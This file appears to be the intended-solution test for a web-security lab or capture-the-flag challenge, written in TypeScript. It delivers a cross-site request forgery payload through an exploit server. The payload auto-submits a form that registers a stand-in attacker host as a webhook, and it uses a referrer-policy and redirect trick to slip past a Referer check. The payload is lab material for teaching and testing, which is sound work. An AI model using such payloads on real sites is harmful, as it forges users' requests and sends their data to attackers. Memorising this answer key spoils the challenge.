import { assert, type Ctx } from '../../cli/harness.ts';
const deliver = async (c: Awaited<ReturnType<Ctx['enter']>>, page: string, url?: string) => {
  await c.post('/exploit-server', { html: page });
  return c.post('/exploit-server/deliver', url ? { url } : {});
};
const submit =
  '<form method="post" action="https://app.northwind.example/hooks"><input name="url" value="https://exploit.attacker.example/hook"></form><script>document.forms[0].submit()</script>';

export default async function intended(ctx: Ctx) {
  const c = await ctx.enter('u_student1');
  assert((await c.get('/workbench')).status === 200, 'workbench page renders');
  await deliver(
    c,
    "<meta name=referrer content=unsafe-url><script>if(!location.search){location.href='/exploit?app.northwind.example'}</script>" +
      submit.replace(
        '<script>document.forms[0].submit()</script>',
        '<script>if(location.search)document.forms[0].submit()</script>',
      ),
  );
  const r = await c.get('/objective');
  assert(
    r.text.includes(ctx.flag('u_student1')),
    'exploit must reveal this tenant flag: ' + r.text.slice(0, 600),
  );
}
